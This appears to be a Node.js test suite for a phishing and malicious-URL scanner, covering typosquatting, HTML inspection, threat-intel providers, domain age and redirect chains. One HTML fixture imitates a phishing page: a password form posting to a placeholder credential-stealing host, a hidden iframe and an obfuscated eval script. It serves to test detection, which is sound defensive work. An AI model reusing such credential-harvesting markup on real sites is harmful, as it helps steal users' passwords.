import test from "node:test";
import assert from "node:assert/strict";
import { analyzeLexicalUrl } from "../utils/lexicalAnalysis.js";
import { analyzeHtmlContent } from "../utils/htmlAnalysis.js";
import { checkThreatIntelligence, checkThreatIntelligenceChain, clearThreatIntelCaches } from "../utils/threatIntel.js";
import { checkUrl } from "../controllers/urlController.js";
import { lookupDomainAge, clearRdapCache } from "../utils/rdapLookup.js";
import { createTtlCache } from "../utils/cache.js";
import generateRiskReport from "../utils/generateRiskReport.js";

test("Lexical analysis detects Unicode homographs and brand typosquatting without false positives on legitimate brands", () => {
    // Cyrillic 'apple.com' homograph
    const homographSignals = analyzeLexicalUrl(new URL("https://xn--80ak6aa92e.com/login"));
    assert.ok(homographSignals.some((s) => s.id === "url.homograph_lookalike"));

    // Brand typosquatting
    const typoSignals = analyzeLexicalUrl(new URL("https://paypal-verify-account.org/signin"));
    assert.ok(typoSignals.some((s) => s.id === "url.brand_typosquatting"));
    assert.ok(typoSignals.some((s) => s.id === "url.credential_lure"));

    // Legitimate brand login URLs must NOT trigger homograph, typosquatting, or credential lure
    const googleSignals = analyzeLexicalUrl(new URL("https://accounts.google.com/signin"));
    assert.equal(googleSignals.length, 0);

    const githubSignals = analyzeLexicalUrl(new URL("https://github.com/login"));
    assert.equal(githubSignals.length, 0);
});

test("Lexical analysis detects suspicious executable paths and open-redirect query parameters", () => {
    const exeSignals = analyzeLexicalUrl(new URL("https://files.example.org/payload.exe"));
    assert.ok(exeSignals.some((s) => s.id === "url.suspicious_path"));

    const redirectQuerySignals = analyzeLexicalUrl(
        new URL("https://example.org/go?redirect=https://evil.example.net/phish")
    );
    assert.ok(redirectQuerySignals.some((s) => s.id === "url.suspicious_query"));
});

test("Static HTML inspection detects password forms, cross-origin actions, meta refresh, and hidden/obfuscated patterns", () => {
    const maliciousHtml = `
        <html>
          <head><meta http-equiv="refresh" content="0;url=https://evil-collector.org/next"></head>
          <body>
            <form action="http://steal-creds.net/submit" method="POST">
              <input type="password" name="pw" />
            </form>
            <iframe src="https://hidden.example.net" style="display:none"></iframe>
            <script>eval(atob("YWxlcnQoMSk="))</script>
          </body>
        </html>
    `;

    const analysis = analyzeHtmlContent(maliciousHtml, "https://legit-looking.com/login");
    assert.equal(analysis.inspected, true);
    assert.equal(analysis.passwordFieldCount, 1);
    assert.equal(analysis.hasCrossOriginForm, true);
    assert.equal(analysis.hasInsecureFormAction, true);
    assert.equal(analysis.hasExternalMetaRefresh, true);
    assert.equal(analysis.hasHiddenIframe, true);
    assert.equal(analysis.hasObfuscatedScript, true);

    const report = generateRiskReport("https://legit-looking.com/login", {
        originalUrl: "https://legit-looking.com/login",
        finalUrl: "https://legit-looking.com/login",
        statusCode: 200,
        contentType: "text/html",
        responseBytes: maliciousHtml.length,
        redirectCount: 0,
        redirectChain: [],
        securityHeaders: {},
        htmlAnalysis: analysis
    });

    assert.ok(report.signals.html.some((s) => s.id === "html.cross_origin_password_form"));
    assert.ok(report.signals.html.some((s) => s.id === "html.insecure_form_action"));
    assert.ok(report.signals.html.some((s) => s.id === "html.meta_refresh"));
    assert.ok(report.signals.html.some((s) => s.id === "html.suspicious_patterns"));
    assert.ok(["HIGH", "CRITICAL"].includes(report.assessment.threatRisk));
});

test("Threat intelligence handles URLhaus/OpenPhish matches, timeouts, and 429 rate limits without treating unavailable as clean", async () => {
    clearThreatIntelCaches();

    // 1. Timeout & rate-limit -> unavailable (never clean, never increases confidence)
    const unavailableFetch = async (url) => {
        if (String(url).includes("urlhaus")) {
            const err = new Error("Timed out");
            err.name = "TimeoutError";
            throw err;
        }
        return {
            ok: false,
            status: 429,
            headers: new Headers({ "retry-after": "30" })
        };
    };

    const unavailableResult = await checkThreatIntelligence("https://example.org/test", {
        fetchImpl: unavailableFetch,
        bypassCache: true
    });
    assert.equal(unavailableResult.status, "unavailable");

    const reportWithUnavailable = generateRiskReport(
        "https://example.org/test",
        null,
        { code: "DNS_FAILED", message: "DNS failure" },
        { threatIntel: unavailableResult }
    );
    assert.equal(reportWithUnavailable.assessment.inspectionConfidence, "NONE");
    assert.equal(reportWithUnavailable.assessment.threatRisk, "UNKNOWN");
    assert.ok(reportWithUnavailable.signals.reputation.some((s) => s.id === "reputation.unavailable"));

    // 2. Confirmed malicious from URLhaus
    clearThreatIntelCaches();
    const maliciousFetch = async (url) => {
        if (String(url).includes("urlhaus")) {
            return {
                ok: true,
                status: 200,
                json: async () => ({
                    query_status: "ok",
                    threat: "malware_download",
                    urlhaus_reference: "https://urlhaus.abuse.ch/url/12345/"
                })
            };
        }
        return {
            ok: true,
            status: 200,
            text: async () => ""
        };
    };

    const maliciousResult = await checkThreatIntelligence("https://bad-host.example/drop.exe", {
        fetchImpl: maliciousFetch,
        bypassCache: true
    });
    assert.equal(maliciousResult.status, "malicious");
    assert.equal(maliciousResult.provider, "urlhaus");

    const maliciousReport = generateRiskReport(
        "https://bad-host.example/drop.exe",
        {
            originalUrl: "https://bad-host.example/drop.exe",
            finalUrl: "https://bad-host.example/drop.exe",
            statusCode: 200,
            contentType: "application/octet-stream",
            responseBytes: 512,
            redirectCount: 0,
            redirectChain: [],
            securityHeaders: {}
        },
        null,
        { threatIntel: maliciousResult }
    );
    assert.equal(maliciousReport.assessment.threatRisk, "CRITICAL");
    assert.ok(maliciousReport.signals.reputation.some((s) => s.id === "reputation.confirmed_malicious"));
});

test("RDAP lookup handles newly registered domains, unsupported TLDs, and timeouts gracefully", async () => {
    clearRdapCache();

    const recentDate = new Date(Date.now() - 5 * 24 * 60 * 60 * 1000).toISOString();
    const youngResult = await lookupDomainAge("https://brand-new.example.com/page", {
        bypassCache: true,
        fetchImpl: async () => ({
            ok: true,
            status: 200,
            json: async () => ({
                events: [{ eventAction: "registration", eventDate: recentDate }]
            })
        })
    });
    assert.equal(youngResult.status, "available");
    assert.ok(youngResult.ageDays <= 6);

    // Newly registered domain alone does NOT make a site malicious (score 10 -> LOW)
    const youngReport = generateRiskReport(
        "https://brand-new.example.com/page",
        {
            originalUrl: "https://brand-new.example.com/page",
            finalUrl: "https://brand-new.example.com/page",
            statusCode: 200,
            contentType: "text/html",
            responseBytes: 100,
            redirectCount: 0,
            redirectChain: [],
            securityHeaders: {
                strictTransportSecurity: true,
                contentSecurityPolicy: true,
                xContentTypeOptions: true,
                xFrameOptions: true,
                referrerPolicy: true,
                permissionsPolicy: true
            }
        },
        null,
        { domainAge: youngResult }
    );
    assert.equal(youngReport.assessment.threatRisk, "LOW");
    assert.ok(youngReport.signals.domain.some((s) => s.id === "domain.newly_registered"));

    // Unsupported TLD (404)
    const unsupported = await lookupDomainAge("something.unknown-tld", {
        bypassCache: true,
        fetchImpl: async () => ({ ok: false, status: 404 })
    });
    assert.equal(unsupported.status, "unsupported_tld");

    // Timeout
    const timedOut = await lookupDomainAge("timeout.example.com", {
        bypassCache: true,
        fetchImpl: async () => {
            const err = new Error("Timed out");
            err.name = "TimeoutError";
            throw err;
        }
    });
    assert.equal(timedOut.status, "unavailable");
});

test("TTL cache expires entries, evicts oldest when full, and supports invalidation", () => {
    const cache = createTtlCache({ maxEntries: 2, defaultTtlMs: 1000 });
    cache.set("a", 1, 1000, 100);
    cache.set("b", 2, 1000, 100);
    assert.equal(cache.get("a", 500), 1);
    // Access "a" refreshed it; adding "c" should evict "b"
    cache.set("c", 3, 1000, 500);
    assert.equal(cache.get("b", 500), undefined);
    assert.equal(cache.get("a", 500), 1);
    // Expiration at t=1200
    assert.equal(cache.get("a", 1200), undefined);
    // Explicit invalidation
    cache.set("d", 4, 1000, 1200);
    cache.delete("d");
    assert.equal(cache.get("d", 1250), undefined);
});

test("H-1: Threat intelligence inspects initial, intermediate, and final URLs without duplicate calls", async () => {
    const seenCalls = [];
    const mockChecker = (maliciousSet, unavailableSet = new Set()) => async (u) => {
        seenCalls.push(u);
        if (unavailableSet.has(u)) {
            return { status: "unavailable", provider: "urlhaus", checkedProviders: [{ provider: "urlhaus", status: "unavailable" }], matches: [] };
        }
        if (maliciousSet.has(u)) {
            return { status: "malicious", provider: "urlhaus", checkedProviders: [{ provider: "urlhaus", status: "malicious" }], matches: [{ provider: "urlhaus", detail: "Listed" }] };
        }
        return { status: "clean", provider: "urlhaus", checkedProviders: [{ provider: "urlhaus", status: "clean" }], matches: [] };
    };

    // 1. Initial URL malicious, final URL clean + duplicate URLs in chain
    seenCalls.length = 0;
    const initMal = await checkThreatIntelligenceChain(
        ["https://evil.example/a", "https://evil.example/a", "https://clean.example/b"],
        { checker: mockChecker(new Set(["https://evil.example/a"])) }
    );
    assert.equal(initMal.status, "malicious");
    assert.equal(seenCalls.length, 2);

    // 2. Intermediate redirect malicious
    const midMal = await checkThreatIntelligenceChain(
        ["https://start.example/1", "https://mid-bad.example/2", "https://end.example/3"],
        { checker: mockChecker(new Set(["https://mid-bad.example/2"])) }
    );
    assert.equal(midMal.status, "malicious");

    // 3. Final URL malicious
    const endMal = await checkThreatIntelligenceChain(
        ["https://start.example/1", "https://end-bad.example/3"],
        { checker: mockChecker(new Set(["https://end-bad.example/3"])) }
    );
    assert.equal(endMal.status, "malicious");

    // 4. All clean
    const allClean = await checkThreatIntelligenceChain(
        ["https://a.example/", "https://b.example/"],
        { checker: mockChecker(new Set()) }
    );
    assert.equal(allClean.status, "clean");

    // 5. Provider unavailable
    const anyUnavail = await checkThreatIntelligenceChain(
        ["https://a.example/", "https://b.example/"],
        { checker: mockChecker(new Set(), new Set(["https://b.example/"])) }
    );
    assert.equal(anyUnavail.status, "unavailable");

    // 6. End-to-end checkUrl controller: initial URL malicious, final URL clean => CRITICAL
    const res = {
        statusCode: 200,
        body: null,
        status(c) { this.statusCode = c; return this; },
        json(b) { this.body = b; return this; }
    };
    await checkUrl(
        { body: { url: "https://evil-entry.org/go" }, user: { id: "507f1f77bcf86cd799439011" } },
        res,
        {
            inspectUrl: async () => ({
                originalUrl: "https://evil-entry.org/go",
                finalUrl: "https://clean-landing.org/",
                statusCode: 200,
                contentType: "text/html",
                responseBytes: 100,
                redirectCount: 1,
                redirectChain: [{ statusCode: 302, from: "https://evil-entry.org/go", to: "https://clean-landing.org/" }],
                securityHeaders: { strictTransportSecurity: true, contentSecurityPolicy: true, xContentTypeOptions: true, xFrameOptions: true, referrerPolicy: true, permissionsPolicy: true }
            }),
            checkThreatIntelligence: mockChecker(new Set(["https://evil-entry.org/go"])),
            lookupDomainAge: async () => ({ status: "not_checked" }),
            Scan: { create: async (doc) => ({ _id: "507f1f77bcf86cd799439099", ...doc }) }
        }
    );
    assert.equal(res.statusCode, 200);
    assert.equal(res.body.reputation.status, "malicious");
    assert.equal(res.body.assessment.threatRisk, "CRITICAL");
});

test("M-1: Typosquatting avoids false positives on short dictionary words while catching real lookalikes", () => {
    for (const benignUrl of ["https://apply.com/", "https://phase.com/", "https://chose.com/", "https://cease.com/"]) {
        const sigs = analyzeLexicalUrl(new URL(benignUrl));
        assert.equal(sigs.some((s) => s.id === "url.brand_typosquatting"), false, `False positive on ${benignUrl}`);
    }

    for (const lookalikeUrl of ["https://app1e.com/", "https://paypa1.com/", "https://microsft.com/"]) {
        const sigs = analyzeLexicalUrl(new URL(lookalikeUrl));
        assert.ok(sigs.some((s) => s.id === "url.brand_typosquatting"), `Expected typosquat signal on ${lookalikeUrl}`);
    }
});

test("M-2: OpenPhish and provider requests reject redirects and oversized feeds safely", async () => {
    clearThreatIntelCaches();
    // Oversized OpenPhish Content-Length
    const oversized = await checkThreatIntelligence("https://example.org/x", {
        bypassCache: true,
        fetchImpl: async (url) => {
            if (String(url).includes("openphish")) {
                return {
                    ok: true,
                    status: 200,
                    headers: new Headers({ "content-length": String(10 * 1024 * 1024) }),
                    text: async () => ""
                };
            }
            return { ok: true, status: 200, json: async () => ({ query_status: "no_results" }) };
        }
    });
    assert.equal(oversized.status, "unavailable");

    // Redirect rejected (fetch with redirect:"error" throws TypeError)
    clearThreatIntelCaches();
    const redirected = await checkThreatIntelligence("https://example.org/y", {
        bypassCache: true,
        fetchImpl: async (_url, init) => {
            assert.equal(init.redirect, "error");
            throw new TypeError("redirect mode is set to error");
        }
    });
    assert.equal(redirected.status, "unavailable");
});
